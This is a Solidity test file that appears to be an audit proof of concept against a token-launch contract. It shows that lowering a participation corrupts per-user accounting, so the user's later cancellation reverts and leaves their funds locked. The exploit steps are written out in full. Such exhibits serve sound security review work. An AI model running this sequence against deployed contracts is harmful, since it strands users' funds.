// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_312_L08_r2 is ExhibitHarness {
    bytes32 gid = "grp2price2x";
    bytes32 uid1 = "attackerUserId1";
    bytes32 uid2 = "victimUserId2";
    bytes32 p1 = "participation1";
    bytes32 p1b = "participation1b";
    bytes32 p2 = "participation2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupGroup();

        // Normal users participate
        _participate(user1, p1, uid1, 1000e18);
        _participate(user2, p2, uid2, 500e18);

        // Probe BEFORE: user2 cancels their fresh participation (must succeed)
        (CancelParticipationRequest memory cr, bytes memory cs) = _cancelReq(user2, p2, uid2);
        vm.prank(user2);
        bool okBefore = _probe("cancel", address(launch), abi.encodeCall(Launch.cancelParticipation, (cr, cs)));
        assertTrue(okBefore, "probe before failed");

        _attacker(user1);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // ATTACK: user1 legitimately updates participation downward (signed by signer)
        UpdateParticipationRequest memory ur = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            prevLaunchParticipationId: p1,
            newLaunchParticipationId: p1b,
            userId: uid1,
            userAddress: user1,
            tokenAmount: 500e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory us = _signRequest(abi.encode(ur));
        vm.startPrank(user1);
        launch.updateParticipation(ur, us);
        vm.stopPrank();

        // Accounting corrupted: user still holds 500 tokens but map says 0
        assertEq(launch.getUserTokensByLaunchGroup(gid, uid1), 0, "userTokens corrupted");

        // Probe AFTER: user1 cancels their fresh participation -> underflow revert, funds locked
        (CancelParticipationRequest memory cr2, bytes memory cs2) = _cancelReq(user1, p1b, uid1);
        vm.prank(user1);
        bool okAfter = _probe("cancel", address(launch), abi.encodeCall(Launch.cancelParticipation, (cr2, cs2)));
        assertFalse(okAfter, "cancel should be bricked by corrupted accounting");

        // user1's currency (1000e18 paid for the remaining 500 tokens) is stuck in the protocol
        assertEq(currency.balanceOf(user1), 1000e18, "user1 funds locked");
    }

    function _setupGroup() private {
        CurrencyConfig memory cc = CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory s = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(gid, address(currency), cc, s);
    }

    function _participate(address user, bytes32 pid, bytes32 uid, uint256 tokenAmount) private {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(user);
        currency.approve(address(launch), _getCurrencyAmount(gid, address(currency), tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _cancelReq(address user, bytes32 pid, bytes32 uid)
        private
        returns (CancelParticipationRequest memory r, bytes memory sig)
    {
        r = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: pid,
            userId: uid,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        sig = _signRequest(abi.encode(r));
    }
}
